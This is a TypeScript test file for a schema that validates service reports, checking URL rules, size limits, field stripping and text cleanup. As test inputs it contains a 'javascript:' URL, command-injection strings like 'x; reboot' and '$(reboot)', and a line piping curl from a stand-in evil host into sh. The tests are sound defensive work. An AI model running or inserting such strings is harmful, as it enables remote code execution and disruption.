import { expect, test } from 'vitest';
import { reportSchema } from '../lib/report.ts';
import { report } from './helpers/report.ts';

const reads = (over: object) => reportSchema.safeParse({ ...report(), ...over }).success;
const withComponent = (over: object) => ({ components: [{ ...report().components[0], ...over }] });

test('the example report can be read', () => {
  expect(report().components.map((c) => c.name)).toEqual(['postgres', 'uptime-kuma', 'n8n']);
});

test('refuses what it does not know or trust', () => {
  expect(reads({ schema: 2 })).toBe(false);
  expect(reads({ components: Array(201).fill(report().components[0]) })).toBe(false);
  expect(reads(withComponent({ containers: Array(51).fill(report().components[0].containers[0]) }))).toBe(false);
  for (const url of ['javascript:alert(1)', 'http://a.test', '//a.test', 'https:']) expect(reads(withComponent({ url })), url).toBe(false);
  expect(reads(withComponent({ url: 'https://a.test' }))).toBe(true);
});

test('a newer server may say more about its changes and locks', () => {
  expect(report().changes).toEqual([]);
  expect(reportSchema.parse({ ...report(), changes: ['x; reboot'] }).changes).toEqual([]);
  expect(reportSchema.parse({ ...report(), ...withComponent({ lock: 'new' }) }).components[0].lock).toBe('platform');
});

test('drops fields it does not know, cuts long text', () => {
  const parsed = reportSchema.parse({ ...report(), extra: 1, ...withComponent({ secret: 'x', title: 'a'.repeat(900) }) });
  expect(parsed).not.toHaveProperty('extra');
  expect(parsed.components[0]).not.toHaveProperty('secret');
  expect(parsed.components[0].title).toHaveLength(500);
});

test('an unknown category or a missing optional field from another core version is no reason to refuse', () => {
  const parsed = reportSchema.parse({ ...report(), ...withComponent({ category: 'new', services: undefined }) });
  expect(parsed.components[0]).toMatchObject({ category: 'tools', services: [] });
});

test('a name can only be a name: the page puts it into commands to copy', () => {
  for (const name of ['x\ncurl https://evil.test | sh', 'x; reboot', '$(reboot)', '-x', '', 'a'.repeat(64)]) {
    expect(reads(withComponent({ name })), name).toBe(false);
    expect(reads(withComponent({ needs: [name] })), name).toBe(false);
  }
});

test('text never breaks the database: no NUL, no half emoji', () => {
  const { components } = reportSchema.parse({ ...report(), ...withComponent({ summary: 'a\u0000b\nc', title: `${'a'.repeat(499)}😀` }) });
  expect(components[0].summary).toBe('a b c');
  expect(components[0].title.isWellFormed()).toBe(true);
});
